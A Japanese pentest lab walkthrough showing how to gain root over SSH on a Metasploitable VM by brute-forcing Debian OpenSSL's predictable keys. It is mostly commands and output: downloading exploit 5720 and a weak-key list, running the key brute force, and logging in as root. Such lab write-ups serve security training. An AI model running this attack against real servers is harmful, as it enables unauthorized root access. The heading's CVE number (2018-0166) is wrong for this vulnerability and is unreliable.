## CVE-2018-0166

対象ポート：22
Debian OpenSSL Package Random Number Generator Weakness

[http://whitelily6u6.hateblo.jp/entry/2017/12/30/235718](http://whitelily6u6.hateblo.jp/entry/2017/12/30/235718)  
上記を参考に攻撃

## Kali Linux

```
root@kali:~# cd Downloads

// 攻撃ソースを取得
root@kali:~/Downloads# wget https://www.exploit-db.com/download/5720
root@kali:~/Downloads# mv 5720 5720.py

// 辞書攻撃のための鍵リストを取得
root@kali:~/Downloads# wget https://github.com/g0tmi1k/debian-ssh/raw/master/common_keys/debian_ssh_rsa_2048_x86.tar.bz2
root@kali:~/Downloads# tar jfx debian_ssh_rsa_2048_x86.tar.bz2

// 鍵リストを使用し総当り
root@kali:~/Downloads# python 5720.py rsa/2048/ [対象サーバIP] root

// 総当り実行中
-OpenSSL Debian exploit- by ||WarCat team|| warcat.no-ip.org
Tested 190 keys | Remaining 32578 keys | Aprox. Speed 38/sec
Tested 385 keys | Remaining 32383 keys | Aprox. Speed 39/sec
Tested 571 keys | Remaining 32197 keys | Aprox. Speed 37/sec
Tested 765 keys | Remaining 32003 keys | Aprox. Speed 38/sec
Tested 927 keys | Remaining 31841 keys | Aprox. Speed 32/sec
.
.
.
Tested 20270 keys | Remaining 12498 keys | Aprox. Speed 38/sec
Tested 20459 keys | Remaining 12309 keys | Aprox. Speed 37/sec
Tested 20654 keys | Remaining 12114 keys | Aprox. Speed 39/sec
Tested 20846 keys | Remaining 11922 keys | Aprox. Speed 38/sec
Tested 21036 keys | Remaining 11732 keys | Aprox. Speed 38/sec
Tested 21229 keys | Remaining 11539 keys | Aprox. Speed 38/sec
Tested 21422 keys | Remaining 11346 keys | Aprox. Speed 38/sec
Tested 21614 keys | Remaining 11154 keys | Aprox. Speed 38/sec

// 結果
Key Found in file: [SSHキー]
Execute: ssh -lroot -p22 -i rsa/2048//[SSHキー] [対象サーバIP]

Tested 21671 keys | Remaining 11097 keys | Aprox. Speed 11/sec

// 対象サーバにSSHログインを実行
root@kali:~/Downloads# ssh -lroot -p22 -i rsa/2048//[SSHキー] [対象サーバIP]

Last login: Thu Oct 17 00:05:45 2019 from :0.0
Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

To access official Ubuntu documentation, please visit:
http://help.ubuntu.com/

root@metasploitable:~# 

// rootでのログイン成功

```